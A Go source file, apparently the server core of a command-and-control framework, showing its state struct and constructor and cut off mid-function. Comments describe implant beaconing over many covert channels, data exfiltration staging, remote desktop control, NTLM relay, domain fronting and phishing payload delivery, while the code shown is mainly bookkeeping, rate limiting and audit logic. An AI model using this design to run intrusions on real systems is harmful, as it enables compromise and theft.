package server

import (
	"context"
	"crypto/tls"
	"crypto/x509"
	"encoding/hex"
	"io"
	"log/slog"
	"net"
	"net/http"
	"os"
	"path/filepath"
	"runtime/debug"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"github.com/gin-gonic/gin"
	"github.com/gorilla/websocket"
	"github.com/prometheus/client_golang/prometheus"
	"github.com/r0si/zshell/internal/config"
	"github.com/r0si/zshell/internal/crypto"
	"github.com/r0si/zshell/internal/db"
	"github.com/r0si/zshell/internal/payload"
	"github.com/r0si/zshell/internal/server/middleware"
	"github.com/r0si/zshell/internal/server/opsec"
	"golang.org/x/sync/singleflight"
	"gorm.io/gorm"
)

// ── Server core: struct, constructor, events, config reload, routes ────────
// Transports live in server_ws.go / server_net.go / server_listeners.go,
// lifecycle in server_lifecycle.go, retention in server_cleanup.go,
// HTTP glue in server_http.go.

type Server struct {
	cfg       *config.Config
	configMu  sync.RWMutex
	db        *gorm.DB
	router    *gin.Engine
	wsClients map[*websocket.Conn]*wsClientConn
	wsMutex   sync.RWMutex
	// wsSlowClientDrops counts reliable frames that could not be queued and
	// therefore cost that client its socket (it resyncs on reconnect). A
	// silent drop is the failure this counter exists to make impossible to
	// miss: see broadcastFanout.
	wsSlowClientDrops atomic.Uint64
	// controlMu guards controlLeases: one live remote-control lease per agent,
	// so two operators cannot inject into the same desktop at once.
	controlMu        sync.Mutex
	controlLeases    map[string]controlHolder
	controlLastSweep time.Time
	// The build-health snapshot belongs to THIS server: it describes this database's build history. A package-level cache let one
	// test's failed builds decide another test's readiness answer, which is how a global cache turns into a flaky suite.
	buildHealthMu     sync.Mutex
	buildHealthCached buildHealthSnapshot
	buildHealthAt     time.Time
	wsUpgrader        websocket.Upgrader
	rateLimiter       *middleware.RateLimiter
	apiRateLimiter    *middleware.APIRateLimiter
	// agentRateLimiter bounds one agent's own check-ins, so an agent that
	// floods cannot spend the allowance of the other agents behind the same
	// address.
	agentRateLimiter *agentRateLimiter
	loginLockout     *loginLockoutTracker
	socksEngine      *socksRelayEngine
	cookieProxy      *cookieProxyEngine
	tunEngine        *tunEngine
	startTime        time.Time

	dnsListener *DNSBeaconListener
	// dnsListenerMu guards the dnsListener pointer: the status poll, the
	// start/stop handlers and shutdown read and swap it concurrently, and an
	// unguarded read raced a start (a half-visible pointer) or a stop.
	dnsListenerMu sync.Mutex
	// transportMu guards the main transport listener handles written by boot
	// goroutines and read by health checks and shutdown.
	transportMu           sync.Mutex
	transportsClosed      bool
	icmpListener          *ICMPBeaconListener
	grpcListener          *GRPCListener
	sshListener           *SSHBeaconListener
	h2cListener           *H2CBeaconListener
	quicListener          *QUICBeaconListener
	smbLn                 net.Listener
	tcpLn                 net.Listener
	udpConn               net.PacketConn
	screenMonitorImplants map[string]time.Time
	screenMonitorMu       sync.Mutex
	// screenMonitorOps is the single-flight reservation for start/stop: DB
	// writes (and plugin hooks) must not run while holding screenMonitorMu,
	// or every frame ingest blocks behind an unrelated task insert.
	screenMonitorOps map[string]screenMonitorOp
	screenFrames     map[string]cachedScreenFrame
	screenFrameMu    sync.RWMutex
	// processCollectAt throttles operator-triggered process snapshots per agent.
	// The process panel refreshes on an interval; without this a 5-second
	// interval queues a process_tree task every 5 seconds, and each one wakes
	// the beacon. A guard here keeps the UI live without flooding the queue.
	processCollectMu sync.Mutex
	processCollectAt map[string]time.Time
	// Chunked screenshots arrive as several `screenshot_chunk` results carrying
	// the capture task id; the server assembles them before the final result is
	// allowed to complete the task. A bare test server lazily creates the map.
	screenshotChunks  map[uint]*screenshotChunkBuffer
	screenshotChunkMu sync.Mutex
	// Auto-exfil staged archives (telegram_pack upload chunks chained by MAC).
	// Lazily created; see stagedArchive in screenshot_chunks.go. Guarded by its
	// own mutex so screenshot staging and archive assembly never share a lock.
	stagedArchives  map[uint]*stagedArchive
	stagedArchiveMu sync.Mutex
	// remoteInputLimiter throttles remote desktop input events per
	// (operator, agent). Value type: zero value works on bare test servers.
	remoteInputLimiter fixedWindowLimiter
	// offlineWarnAt is the unix-nanos of the last "OfflineThreshold is
	// invalid" warning; the getter runs per beacon and per poll, so the warn
	// is rate-limited (see offlineThreshold). Zero value works on bare test
	// servers.
	offlineWarnAt atomic.Int64

	// WebRTC live desktop hub (Pion sessions + embedded TURN). Lazily created
	// so bare test servers and operators who leave webrtc.enabled=false do not
	// allocate or bind anything.
	webrtc       *webrtcHub
	webrtcInitMu sync.Mutex

	// P0-3: rportfwd (reverse port forward)
	rportfwdListeners map[string]*rportfwdRelay
	rportfwdMu        sync.Mutex
	// rportfwdNextID allocates globally-unique operator conn IDs across all
	// relays: per-relay counters restart at 1, so two relays for one agent
	// would otherwise share connIDs and cross-deliver agent data frames.
	rportfwdNextID atomic.Uint64

	// lportfwd: agent-local listeners tunneled through the beacon; the
	// teamserver dials the final target on the agent's behalf. Keyed by the
	// frame ConnID chosen by the agent.
	lportfwdTargets map[string]*lportfwdTarget // key: agentID|connID (cross-agent hijack fix)
	lportfwdMu      sync.Mutex
	// lportfwdDeclared tracks operator-declared targets per agent
	// (from lportfwd_start task commands). lportfwd_connect frames must
	// match one — otherwise a compromised implant gets an arbitrary-dial
	// SSRF primitive into the teamserver's network.
	lportfwdDeclared map[string]map[string]bool

	// Build artifact cache for reusing compiled binaries across builds
	buildCache *BuildCache

	trafficLog     *trafficRing
	trafficBytes   *trafficByteAccumulator
	updateState    updateCheckState
	updateBootOnce sync.Once

	// Server-side traffic auto-adapt loop: last set_sleep trigger per agent.
	// RWMutex because the per-beacon hot path only reads the timestamp.
	autoAdaptMu   sync.RWMutex
	autoAdaptLast map[string]time.Time

	// Domain fronting
	domainFrontDomains []string
	domainFrontMu      sync.Mutex
	domainFrontAuto    bool
	domainFrontStatus  map[string]*frontDomainState

	// WebSocket hub
	wsHub        *WebSocketHub
	wsHubOnce    sync.Once
	shutdownOnce sync.Once

	// Operator WebSocket sessions (real-time updates)
	operatorSessions *operatorSessionTracker

	// Event system
	eventManager *EventManager

	// AI runs are detached from individual HTTP requests. The broker only keeps
	// live subscribers and cancellation handles; replayable events live in DB.
	aiRunsMu      sync.Mutex
	aiRuns        *aiRunBroker
	aiRunCreateMu sync.Mutex

	// Cached streaming Transport (cloned once per base Transport with
	// ResponseHeaderTimeout) so LLM turns reuse TCP/TLS connections instead of
	// leaking a fresh Transport pool per request.
	aiStreamMu    sync.Mutex
	aiStreamBase  *http.Transport
	aiStreamTrans *http.Transport

	// Automatic (headless) AI runs: budget state and lazy init. Trigger
	// goroutines are tracked on s.wg so shutdown drains them. The gate
	// serializes starting one with Shutdown closing it.
	aiAutoState  *aiAutoState
	aiAutoOnce   sync.Once
	aiAutoGate   sync.Mutex
	aiAutoClosed bool

	// Per-(agent,domain) consecutive-failure fuse for credential checks
	credCheckFuse *credCheckFuseTracker

	// Beacon cipher removed, use ECDH session encryption (cfg.Crypto.Key = "ecdh:")

	// ECDH session manager (nil = disabled / old XOR mode)
	sessionManager *crypto.SessionManager

	// v3 per-implant registration secret store (seals/unseals reg secrets).
	// Guarded by regSecretsMu so hot-reload master-key rotation never races
	// concurrent beacon authentication or payload build minting.
	regSecretsMu sync.RWMutex
	regSecrets   *crypto.RegSecretStore
	// regKeyCache memoizes unsealed keys by public secret id. Cleared whenever
	// regSecrets is rebuilt (master-key rotation) so a rotated store can never
	// serve a key unsealed under the previous master. See regkey_cache.go.
	regKeyCache regKeyCache

	// Per-agent bookkeeping for online network-config refresh (config-over-wire
	// on encrypted beacon responses). Lazily initialised; see
	// beacon_netconfig.go.
	networkConfigMu         sync.Mutex
	networkConfigDelivered  map[string]networkConfigDelivery
	networkConfigGeneration uint64

	monitorCollector *MonitorCollector

	// Circuit breaker for listener health
	circuitBreaker *CircuitBreaker

	// Optimizations
	configReloader *ConfigReloader
	backupManager  *BackupManager
	configPath     string
	// noAccountAuth is the desktop single-exe operator mode: no login, no
	// session cookie, no CSRF — the operator plane is loopback-only and every
	// request is attributed to the single operator row.
	noAccountAuth bool
	ctx           context.Context
	ctxCancel     context.CancelFunc
	wg            sync.WaitGroup
	// updateWg tracks the hot-update goroutine. It is deliberately separate
	// from wg: the update ends by shutting the server down, and a worker
	// that waits for the waitgroup it belongs to can never be released.
	updateWg sync.WaitGroup
	// fastStop makes the shutdown cut in-flight requests instead of
	// draining them. The hot update uses it: the process is about to be
	// replaced, so a graceful drain would only add downtime.
	fastStop atomic.Bool

	// Extra listeners started dynamically via the UI (create listener).
	// Each entry is keyed by "scheme://host:port".
	extraListeners        map[string]io.Closer
	extraListenersAborted map[string]bool
	extraListenersClosed  bool
	extraListenersMu      sync.Mutex

	// Dedicated read-only payload hosting listener (config payload_host.*).
	// Kept outside extraListeners: it is not a C2 transport and the
	// operator-plane listener-health view must not list it as one.
	payloadHostSrv *payloadHost
	payloadHostMu  sync.Mutex
	// Delivery instrumentation (landing-page opens + payload downloads),
	// recorded by the payload host and the panel download route and read
	// through GET /api/payloads/events. In-memory, bounded, lazily evicted.
	payloadEvents payloadEventLog

	// External MCP server listener (config mcp.*), nil when disabled.
	mcpSrv *mcpServer
	mcpMu  sync.Mutex

	// Runtime memory-module registry + single-use dispatch tokens.
	runtimeModules   *runtimeModuleStore
	runtimeModulesMu sync.Mutex

	// Serializes rollout scheduler advances and operator rollout actions, so a
	// wave is never evaluated and dispatched twice at the same time.
	rolloutMu sync.Mutex

	// Opt-in profiling listener (config server.pprof_addr). Kept out of
	// extraListeners on purpose: those entries are operator listeners and the
	// listener-health endpoint walks them, while this one only ever serves
	// /debug/pprof. nil when profiling is disabled.
	pprofSrv  *http.Server
	pprofAddr string
	pprofMu   sync.Mutex

	metrics *MetricsCollector

	// GeoIP lookup concurrency limiter
	geoIPSem chan struct{}

	// Task result background worker pool: limits concurrent goroutines spawned
	// for callbacks, plugin hooks, and token processing to prevent OOM under load.
	taskWorkerSem chan struct{}

	// Async audit pipeline: request paths enqueue, a single worker owns the
	// hash chain (auditLastHash) and persists batches. auditQueue is nil
	// until startAuditWorker runs (unit tests keep the sync fallback).
	auditQueue    chan []db.AuditLog
	auditLastHash string
	auditDropped  atomic.Int64
	// auditSpilled counts entries that could not be written to the database and
	// were parked on disk for a later attempt (see audit_spill.go). A spill is
	// not a loss, but it is a backlog an operator should see.
	auditSpilled atomic.Int64
	// auditTamperID is the row id of the last reported chain-integrity failure,
	// so /ready polls do not re-log the same finding every few seconds.
	auditTamperMu sync.Mutex
	auditTamperID uint
	// auditAnchorFile records the chain head outside the audit table. Resolved at
	// startup (initAuditAnchor) because the audit path must not take configMu.
	auditAnchorFile string
	// auditSigningSeed is the hex Ed25519 seed for per-row and anchor signatures.
	// Empty means legacy hash-only mode (no key configured).
	auditSigningSeed string
	// auditVerdict* cache the chain verdict for the UI health endpoint.
	auditVerdictMu sync.Mutex
	auditVerdict   auditChainVerdict
	auditVerdictAt time.Time
	// durationStatsCache shortens the statistics read for the console's polling (see
	// duration_stats_cache.go); the read costs ~28 ms per 5000-row window. statsCache() creates it on
	// first use so every construction path has one.
	durationStatsCache     *durationStatsCache
	durationStatsCacheOnce sync.Once
	// engagementWarns dedupes deadline notifications per implant+deadline.
	engagementWarns *engagementWarnTracker

	// Backlog metric label hygiene: agents currently exported as per-agent
	// gauge series, so drained agents can be pruned.
	backlogAgents   map[string]struct{}
	backlogAgentsMu sync.Mutex

	// NTLM relay session tracking
	ntlmRelays *ntlmRelayStore

	// Parsed v2 profile files keyed by path (mtime+size invalidated, and
	// explicitly cleared on API save/delete).
	v2ProfileCache v2ProfileCache

	// Bulk operation history ring buffer. bulkHistorySeq feeds the row ids, which
	// must stay unique after the ring wraps (the console keys its list by them).
	bulkHistory    []BulkResult
	bulkHistorySeq uint64
	bulkHistoryMu  sync.Mutex

	// Per-agent task queue depth tracking (agentID → pending task count)
	agentPendingTasks   map[string]int
	agentPendingTasksMu sync.Mutex

	// Login-log country resolution runs off the request path: the panel
	// enqueues IPs it could not find in the cache and returns immediately,
	// and a single rate-limited worker fills `login_geos` in the background.
	// A provider call inside the request would make opening the audit page
	// wait on ip-api/taobao (seconds per uncached IP, and taobao enforces
	// ~1 QPS).
	loginGeoOnce sync.Once
	loginGeoCh   chan string

	// Beacon deduplication: track recently processed beacon fingerprints.
	// beaconDedupOrder is the insertion FIFO that bounds the map without an
	// O(cache) scan per beacon once the fleet exceeds the cap (see
	// evictDedupOldest).
	beaconDedupMu    sync.Mutex
	beaconDedupCache map[string]time.Time
	beaconDedupOrder []dedupStamp
	beaconDedupHead  int

	// Protocol negotiation notices: agentID → when the agent was last told
	// about its protocol version. Keeps a beaconing agent from writing the
	// same notice to the audit log on every check-in.
	protocolNoticeMu sync.Mutex
	protocolNotices  map[string]time.Time

	// Per-agent seq flood lockout (agentID → unlock time). Set by acceptSeq
	// when a frame sequence jump exceeds the hard cap; guards the replay
	// window against a key-holding actor replay-flooding a valid frame.
	seqLockoutMu sync.Mutex
	seqLockout   map[string]time.Time

	// P2P relay: nesting depth travels explicitly with processRelayedEnvelopes
	// (see beacon_relay.go); no server-global counter is kept.

	// Task result idempotency: agentID + result id → processed timestamp.
	// Results re-sent after a dropped frame carry a new envelope seq, so
	// dedupe on the agent-supplied result id instead. The insertion FIFO
	// bounds the map the same way the beacon cache does.
	resultDedupeMu    sync.Mutex
	resultDedupeCache map[string]time.Time
	resultDedupeOrder []dedupStamp
	resultDedupeHead  int

	// Phishing landing page rate limiting keyed by token+IP

	// External C2 channels (WebSocket relay, Discord, Slack)
	extC2Channels map[string]*extC2WSChannel
	// extC2Runners tracks LIVE poller instances (Discord/Slack) so a deleted
	// channel can actually be stopped — previously the delete handler only
	// removed the metadata entry and the run loop kept reconnecting with the
	// "deleted" bot token until process restart.
	extC2Runners    map[string]extC2Runner
	extC2ChannelsMu sync.Mutex
	extC2TaskQueue  map[string][]extC2Task
	extC2TaskMu     sync.Mutex
	extC2Notify     map[string]chan struct{} // per-channel notification for push-based task delivery

	// Async build job tracking
	buildJobs   map[string]*BuildJob
	buildJobsMu sync.RWMutex

	// Serialized build execution queue: heavy go/garble toolchain invocations
	// are queued through a single worker so concurrent generate requests cannot
	// exhaust CPU/disk. Lazily initialized on first submit.
	buildQueue     chan *queuedBuild
	buildQueueOnce sync.Once

	// buildSem bounds total concurrent toolchain invocations (queue worker AND
	// synchronous stager/one-liner/shellcode builds) so a flood of generate
	// requests cannot exhaust CPU/RAM. Lazily initialized on first submit.
	buildSem chan struct{}

	// buildGroup coalesces identical cache-miss builds while each job retains
	// ownership of its own materialized artifact.
	buildGroup singleflight.Group

	// buildFlights identifies the current singleflight leader so cancellation
	// can wait for cache publication without delaying canceled waiters.
	buildFlights sync.Map

	// buildArtifactMaterializer is an optional deterministic test seam; normal
	// server operation always uses materializeBuildArtifact.
	buildArtifactMaterializer func(cachePath, finalPath string) (string, error)

	// transientArtifacts tracks generated files (stager/one-liner builds) that
	// are served once and never tracked as BuildJobs, so they must be reaped
	// separately to avoid unbounded growth of data/agents.
	transientArtifacts   map[string]time.Time
	transientArtifactsMu sync.Mutex

	// Serializes lazy /stage stage-2 payload builds per token so concurrent
	// fetches for the same token do not trigger redundant toolchain builds.

	// Main HTTP server (for graceful shutdown)
	httpServer *http.Server

	// Optional second engine that serves the operator plane on its own port
	// (server.console_listen). Nil means the operator plane shares s.router.
	consoleRouter *gin.Engine
	// The HTTP server for that engine, kept for shutdown.
	consoleHTTPServer *http.Server
	// The bound address of that engine, for logs and for the readiness check.
	consoleAddr string

	// In-flight request tracker for graceful shutdown
	inFlight *middleware.InFlightTracker

	// Bounded admission for the beacon plane: the rate limiter counts arrivals per
	// window, this bounds work in progress. Nil disables the cap.
	beaconInFlight     chan struct{}
	beaconInFlightWait time.Duration

	// Flapping suppression: track last status event time per agent
	agentStatusCooldown   map[string]time.Time
	agentStatusCooldownMu sync.Mutex

	// Reusable HTTP clients with connection pooling
	httpClient     *http.Client
	httpClientLong *http.Client

	// Cached automation rules and atomic in-memory cooldown stamps
	automationRules   []AutomationRule
	automationRulesMu sync.RWMutex
	automationRulesAt time.Time
	ruleLastTriggered map[string]time.Time

	// Nav stats cache (keyed by tenant id; 0 = legacy/unscoped operators)
	navStatsCache   map[uint]navStatsEntry
	navStatsCacheMu sync.RWMutex

	// Distinct task types for the filter dropdown, keyed by tenant id. The
	// DISTINCT scan measured ~410 µs per page load (pure-Go SQLite, 4 000
	// tasks) even with the covering (tenant_id, type) index, and the set
	// changes only when a new task type is queued.
	taskTypesCache   map[uint]taskTypesCacheEntry
	taskTypesCacheMu sync.Mutex

	// Latest per-agent link-quality snapshot from beacons (RTT/loss). Bounded
	// by fleet size and swept on the 24h cleanup; see link_quality_state.go.
	linkQuality   map[string]linkQualitySnapshot
	linkQualityMu sync.RWMutex

	// SIEM webhook for security event forwarding (guarded by siemMu for hot-reload safety)
	siemMu sync.RWMutex
	siem   *SIEMWebhook

	// Async email notification concurrency cap (lazily initialized on first send)
	emailSemOnce sync.Once
	emailSem     chan struct{}

	// TLS fingerprint randomization (JARM/JA3), guarded by tlsFingerprintMu for hot-reload safety
	tlsFingerprintMu sync.RWMutex
	tlsFingerprint   *TLSFingerprintManager

	// Password change rate limiter (userID → last change time)
	pwdChangeTimes   map[uint]time.Time
	pwdChangeTimesMu sync.Mutex

	// Hot-reloadable TLS server cert/key pair (mtime-checked per handshake)
	tlsCerts *tlsCertLoader

	// Operator-plane mTLS: cached CA pool verifying operator client certs.
	// Loaded once at startup (restart to rotate); nil until then.
	operatorCAPool     *x509.CertPool
	operatorCALoadOnce sync.Once

	// OPSEC adaptive threat manager
	stageBuildLocks   map[string]*stageTokenLock
	stageBuildLocksMu sync.Mutex
	opsecAdaptive     *opsec.AdaptiveManager

	// Chunked file-transfer HMAC integrity chain state
	fileChains *fileChainState

	// Fleet kill-switch broadcast state (mirrors the KillSwitch DB row; the
	// beacon hot path reads this cache instead of querying on every check-in)
	killSwitchMu    sync.RWMutex
	killSwitchArmed bool
	killSwitchToken string
}

// BulkResult tracks a batch command operation.
type BulkResult struct {
	ID        int            `json:"id"`
	Timestamp time.Time      `json:"timestamp"`
	Command   string         `json:"command"`
	TaskType  string         `json:"task_type"`
	Created   int            `json:"tasks_created"`
	Skipped   int            `json:"skipped_locked"`
	Failed    int            `json:"failed"`
	Deduped   int            `json:"deduped"`
	Failures  []batchFailure `json:"failures,omitempty"`
	Operator  string         `json:"operator"`
	// TenantID scopes the in-memory history: the bulk endpoints returned every
	// tenant's commands (and their command strings, which can carry credentials)
	// to any operator with the permission.
	TenantID uint `json:"tenant_id"`
}

const maxBulkHistory = 50

func New(cfg *config.Config, database *gorm.DB) *Server { // config-lock: constructor, no reloader or HTTP server yet
	payload.SetConfiguredGoProxy(cfg.Implant.GoProxy)
	gin.SetMode(gin.ReleaseMode)

	if err := middleware.InitJWTSecret(cfg, ""); err != nil {
		slog.Error("Failed to initialize JWT secret", "err", err)
		os.Exit(1)
	}
	if err := middleware.InitCSRFSecret(cfg); err != nil {
		slog.Error("Failed to initialize CSRF secret", "err", err)
		os.Exit(1)
	}
	crypto.InitLootEncryption(cfg.Crypto.LootKey)
	crypto.InitExtC2Encryption(cfg.Crypto.ExtC2Key)

	inFlight := middleware.NewInFlightTracker()

	r := gin.New()
	r.RedirectTrailingSlash = false
	// Secure default: do NOT trust X-Forwarded-For / X-Real-IP headers unless the
	// operator explicitly configures trusted proxy IPs/CIDRs. Otherwise any client
	// can spoof the header to bypass login lockout, account lockout, and rate limits.
	if len(cfg.Server.TrustedProxies) > 0 {
		if err := r.SetTrustedProxies(cfg.Server.TrustedProxies); err != nil {
			slog.Error("Invalid trusted_proxies config; refusing forwarded client IPs", "error", err, "proxies", cfg.Server.TrustedProxies)
			_ = r.SetTrustedProxies(nil)
			middleware.SetTrustedProxyIPs(nil)
		} else {
			middleware.SetTrustedProxyIPs(cfg.Server.TrustedProxies)
		}
	} else {
		_ = r.SetTrustedProxies(nil) // nil never errors: only a CIDR list can fail validation
		middleware.SetTrustedProxyIPs(nil)
	}
	r.Use(gin.Recovery())
	r.Use(inFlight.Middleware())
	r.Use(middleware.RequestID())
	r.Use(middleware.SecurityHeaders(cfg.Server.TLSEnabled))
	r.Use(middleware.NoCache())
	r.Use(middleware.ErrorHandler())

	s := &Server{
		cfg:                   cfg,
		db:                    database,
		router:                r,
		durationStatsCache:    newDurationStatsCache(),
		wsClients:             make(map[*websocket.Conn]*wsClientConn),
		loginLockout:          newLoginLockoutTracker(),
		socksEngine:           newSocksRelayEngine(),
		cookieProxy:           newCookieProxyEngine(),
		tunEngine:             newTunEngine(),
		startTime:             time.Now(),
		screenMonitorImplants: make(map[string]time.Time),
		screenMonitorOps:      make(map[string]screenMonitorOp),
		screenFrames:          make(map[string]cachedScreenFrame),
		processCollectAt:      make(map[string]time.Time),
		rportfwdListeners:     make(map[string]*rportfwdRelay),
		lportfwdTargets:       make(map[string]*lportfwdTarget),
		lportfwdDeclared:      make(map[string]map[string]bool),
		trafficLog:            newTrafficRing(),
		trafficBytes:          newTrafficByteAccumulator(),
		autoAdaptLast:         make(map[string]time.Time),
		eventManager:          NewEventManager(database),
		operatorSessions:      &operatorSessionTracker{sessions: make(map[uint]*WSOperatorSession)},
		credCheckFuse:         newCredCheckFuseTracker(),
		extraListeners:        make(map[string]io.Closer),
		domainFrontStatus:     make(map[string]*frontDomainState),
		agentPendingTasks:     make(map[string]int),
		beaconDedupCache:      make(map[string]time.Time),
		seqLockout:            make(map[string]time.Time),
		agentStatusCooldown:   make(map[string]time.Time),
		ntlmRelays:            newNTLMRelayStore(),
		backlogAgents:         make(map[string]struct{}),
		extC2Channels:         make(map[string]*extC2WSChannel),
		extC2Runners:          make(map[string]extC2Runner),
		extC2TaskQueue:        make(map[string][]extC2Task),
		extC2Notify:           make(map[string]chan struct{}),
		buildJobs:             make(map[string]*BuildJob),
		buildCache:            &BuildCache{},
		geoIPSem:              make(chan struct{}, GeoIPSemaphoreSize),
		taskWorkerSem:         make(chan struct{}, TaskWorkerPoolSize),
		wsUpgrader: websocket.Upgrader{
			ReadBufferSize:  WSReadBufSize,
			WriteBufferSize: WSWriteBufSize,
			CheckOrigin: func(r *http.Request) bool {
				return allowedOrigin(cfg, r)
			},
		},
		httpClient: &http.Client{
			Timeout: HTTPClientShortTimeout,
			Transport: &http.Transport{
				MaxIdleConns:        HTTPMaxIdleConns,
				MaxIdleConnsPerHost: HTTPMaxIdleConnsPerHost,
				IdleConnTimeout:     HTTPIdleConnTimeout,
				TLSClientConfig: &tls.Config{
					MinVersion: tls.VersionTLS12,
				},
			},
		},
		httpClientLong: &http.Client{
			Timeout: HTTPClientLongTimeout,
			Transport: &http.Transport{
				MaxIdleConns:        HTTPClientMaxIdleConns,
				MaxIdleConnsPerHost: HTTPClientMaxIdlePerHost,
				IdleConnTimeout:     HTTPIdleConnTimeout,
				TLSClientConfig: &tls.Config{
					MinVersion: tls.VersionTLS12,
				},
			},
		},
	}

	s.ctx, s.ctxCancel = context.WithCancel(context.Background())
	s.aiRuns = newAIRunBroker()
	s.initializeAIRuns()

	// Beacon dedup cache cleanup (bounded to prevent memory exhaustion)
	s.wg.Add(1)
	go func() {
		defer s.wg.Done()
		defer func() {
			if r := recover(); r != nil {
				slog.Error("recovered from panic", "err", r, "stack", string(debug.Stack()))
			}
		}()
		ticker := time.NewTicker(BeaconDedupCleanup)
		defer ticker.Stop()
		for {
			select {
			case <-ticker.C:
				s.sweepBeaconDedupCaches(time.Now())
			case <-s.ctx.Done():
				return
			}
		}
	}()

	s.inFlight = inFlight

	// Beacon-plane admission control. Built from the same config as the rate limiter:
	// while the pool can now serve many connections, a burst of check-ins must not be
	// able to occupy all of them and starve the console.
	s.beaconInFlight = beaconInFlightLimitFromConfig(cfg.RateLimit.Beacon.MaxInFlight)
	s.beaconInFlightWait = time.Duration(cfg.RateLimit.Beacon.InFlightWaitMS) * time.Millisecond

	// Initialize rate limiters with context for graceful shutdown
	s.rateLimiter = middleware.NewRateLimiter(s.ctx, cfg.RateLimit.Beacon.Limit, time.Duration(cfg.RateLimit.Beacon.Window)*time.Second)
	s.agentRateLimiter = newAgentRateLimiter(cfg.RateLimit.Beacon.Limit, time.Duration(cfg.RateLimit.Beacon.Window)*time.Second)
	s.apiRateLimiter = middleware.NewAPIRateLimiter(s.ctx, cfg.RateLimit.API.Capacity, cfg.RateLimit.API.Rate)

	// Start periodic cleanup for login lockout entries
	s.loginLockout.startCleanup(s.ctx, cfg.RateLimit.Login.Window)

	// Start periodic cleanup for beacon seq-flood lockout entries (S5)
	s.startSeqLockoutCleanup(s.ctx)

	// Warn an operator a day before an engagement deadline stops work (see engagement_warnings.go).
	s.engagementWarns = newEngagementWarnTracker()
	s.wg.Add(1)
	go func() {
		defer s.wg.Done()
		s.runEngagementWarnings(s.ctx)
	}()

	// Beacon payload encryption via ECDH session (cfg.Crypto.Key = "ecdh:")
	if strings.HasPrefix(cfg.Crypto.Key, "ecdh:") {
		sm, err := crypto.NewSessionManagerWithCipher(crypto.DefaultSessionMaxAge, cfg.Crypto.SessionCipher)
		if err != nil {
			slog.Error("Failed to initialize ECDH session manager, falling back to XOR", "err", err)
		} else {
			s.sessionManager = sm
			slog.Info("ECDH session encryption enabled", "session_cipher", sm.Cipher())
		}
	}

	// v3 per-implant registration secret store (server-side sealing key
	// derived from the master beacon key; never embedded in payloads).
	if beaconKeyHex := cfg.Server.BeaconKey; beaconKeyHex != "" {
		if master, err := hex.DecodeString(beaconKeyHex); err == nil && len(master) > 0 {
			s.regSecrets = crypto.NewRegSecretStore(master)
			s.regKeyCache.clear() // never serve keys unsealed under a previous master
			slog.Info("v3 per-implant registration secrets enabled")
		}
	}

	// Initialize build cache
	buildCache, err := NewBuildCache(BuildCacheConfig{})
	if err != nil {
		slog.Warn("Failed to initialize build cache", "error", err)
	} else {
		s.buildCache = buildCache
	}

	// Periodic cleanup of stale ECDH sessions to prevent unbounded map growth.
	// Interval-aware: a session idle longer than max(30min, 3x its agent's
	// sleep interval) is dropped. A static 30min cutoff would evict every
	// legitimate long-sleep agent, forcing a re-handshake storm on wake.
	if s.sessionManager != nil {
		s.wg.Add(1)
		go func() {
			defer s.wg.Done()
			ticker := time.NewTicker(5 * time.Minute)
			defer ticker.Stop()
			for {
				select {
				case <-ticker.C:
					s.sweepECDHSessions()
				case <-s.ctx.Done():
					return
				}
			}
		}()
	}

	// Periodic cleanup of orphaned v3 registration secrets: a secret is created
	// before the toolchain runs, so a failed build leaves an unbound, unusable
	// row. Sweep unbound secrets older than server.reg_secret_orphan_ttl_hours
	// (default 7 days) at startup and hourly; the authentication path also
	// rejects expired unbound secrets between sweeps, so a stale build secret
	// cannot enroll an agent just because the tick has not fired yet. The same
	// pass prunes the online network-config delivery bookkeeping.
	if s.regSecrets != nil {
		s.wg.Add(1)
		go func() {
			defer s.wg.Done()
			cleanup := func() {
				s.cleanupOrphanedRegSecrets(s.regSecretOrphanTTL())
				s.pruneNetworkConfigDeliveries(time.Now().Add(-networkConfigDeliveryTTL))
			}
			cleanup()
			ticker := time.NewTicker(time.Hour)
			defer ticker.Stop()
			for {
				select {
				case <-ticker.C:
					cleanup()
				case <-s.ctx.Done():
					return
				}
			}
		}()
	}

	s.apiRateLimiter.SetWhitelist(cfg.RateLimit.API.Whitelist)

	s.metrics = NewMetricsCollector(s)
	s.metrics.Register(prometheus.DefaultRegisterer)
	// Feed beacon 429s into Prometheus. middleware cannot import server (cycle),
	// so the limiter exposes a rejection callback.
	s.rateLimiter.SetOnLimit(func() {
		if s.metrics != nil {
			s.metrics.BeaconRateLimitedTotal.Inc()
		}
	})
	r.Use(metricsMiddleware(s.metrics))
	if s.socksEngine != nil {
		s.socksEngine.SetDropCounter(s.metrics.SocksDroppedTotal)
	}
	if s.tunEngine != nil {
		s.tunEngine.SetDropCounter(s.metrics.SocksDroppedTotal)
	}
	if s.eventManager != nil {
		s.eventManager.SetDropCounter(s.metrics.EventDroppedTotal)
	}

	if cfg.SIEM.Enabled && cfg.SIEM.URL != "" {
		s.siem = NewSIEMWebhook(s, cfg.SIEM.URL, cfg.SIEM.Token, cfg.SIEM.Actions)
		s.siem.ReloadRules()
		slog.Info("SIEM webhook enabled", "url", cfg.SIEM.URL)
	}

	// Two-man rule is secure-by-default; an explicit opt-out deserves a
	// loud warning because dangerous tasks then execute on single dispatch.
	if !cfg.Security.RequireApproval {
		slog.Warn("security.require_approval is OFF: dangerous tasks (dcsync, lateral, persistence, …) execute without a second operator's approval")
	}

	// TLS fingerprint randomization (JARM/JA3)
	s.initTLSFingerprint()

	// Password change rate limiter
	s.pwdChangeTimes = make(map[uint]time.Time)

	// Hot-reloadable server cert pair (eager load happens in configureTLS,
	// preserving the old fail-fast timing when TLS is enabled).
	s.tlsCerts = newTLSCertLoader(s.cfg.Server.CertFile, s.cfg.Server.KeyFile)

	// OPSEC adaptive threat manager
	s.opsecAdaptive = opsec.NewAdaptiveManager()
	s.opsecAdaptive.StartDecayLoop()

	s.fileChains = newFileChainState()

	// Fleet kill-switch broadcast state
	s.reloadKillSwitchState()

	// NOTE: setupRoutes() is NOT called here. Call SetupRoutes() after
	// configure the routes; the Teamserver serves JSON API and WebSocket traffic only.

	// Register event handlers
	s.eventManager.On(EventImplantCheckin, func(evt Event) {
		s.dispatchEvent(evt, true)
	})
	s.eventManager.On(EventImplantDisconnect, func(evt Event) {
		s.dispatchEvent(evt, true)
	})
	s.eventManager.On(EventTaskComplete, func(evt Event) {
		s.dispatchEvent(evt, false)
	})
	s.eventManager.On(EventTaskFail, func(evt Event) {
		// Failures go through the alert/notification path so operators get
		// pushed on task errors, not just webhooks/email.
		s.dispatchEvent(evt, true)
	})
	s.eventManager.On(EventCredentialFound, func(evt Event) {
